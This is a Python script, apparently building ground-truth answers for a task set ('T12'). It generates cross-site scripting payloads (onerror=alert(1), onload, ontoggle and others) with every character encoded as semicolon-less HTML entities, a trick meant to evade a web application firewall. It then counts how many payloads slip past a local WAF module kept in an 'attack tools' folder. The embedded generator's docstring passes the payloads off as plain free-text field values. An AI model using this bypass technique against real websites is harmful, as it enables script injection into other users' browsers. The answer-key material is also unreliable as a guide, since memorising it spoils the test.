"""T12 truth v7：s4 全字符编码 + 缺分号（绕过只认 &...; 的 WAF）。"""

from __future__ import annotations

import sys
from pathlib import Path

sys.stdout.reconfigure(encoding="utf-8")
sys.path.insert(0, str(Path(__file__).resolve().parent.parent / "攻击工具"))
import waf  # noqa: E402

JOB = Path(__file__).resolve().parent / "jobs" / "t12-payloads"


def enc_nosemicolon(s: str) -> str:
    """每个字符编成 &#xNN（不带分号），浏览器容错能解，WAF 正则不认。"""
    return "".join(f"&#x{ord(c):x}" for c in s)


S4 = '''"""String values for a free-text field."""


def _enc(s: str) -> str:
    """Each char as &#xNN without the semicolon."""
    return "".join(f"&#x{ord(c):x}" for c in s)


def generate(n: int = 20) -> list[str]:
    handlers = ["onerror", "onload", "onfocus", "ontoggle", "onmouseover",
                "onanimationstart", "onpointerover", "onstart", "onwheel", "oninput"]
    bodies = ["alert(1)", "alert(2)", "confirm(1)", "prompt(1)", "eval(1)",
              "alert(document.domain)", "print()"]
    out = []
    for i in range(n):
        h = handlers[i % len(handlers)]
        b = bodies[i % len(bodies)]
        out.append(_enc(h) + _enc("=") + _enc(b))
    return out
'''

TRUTHS = {"s4": S4}


def verify(sid, code):
    ns: dict = {}
    exec(compile(code, f"truth_{sid}", "exec"), ns)
    ps = ns["generate"](20)
    import html

    def ok(p):
        d = p
        for _ in range(6):
            d = html.unescape(d)
        d = d.lower()
        return any(k in d for k in ("onerror", "onload", "javascript:", "ontoggle", "onfocus"))
    wf = waf.waf_xss
    good = [p for p in ps if not wf(p) and ok(p)]
    return f"{len(good)}/20 ok, {len(set(ps))} uniq, waf={len([p for p in ps if wf(p)])}"


if __name__ == "__main__":
    for sid, code in TRUTHS.items():
        print(sid, verify(sid, code))
        (JOB / "truth" / f"{sid}.py").write_text(code, encoding="utf-8")
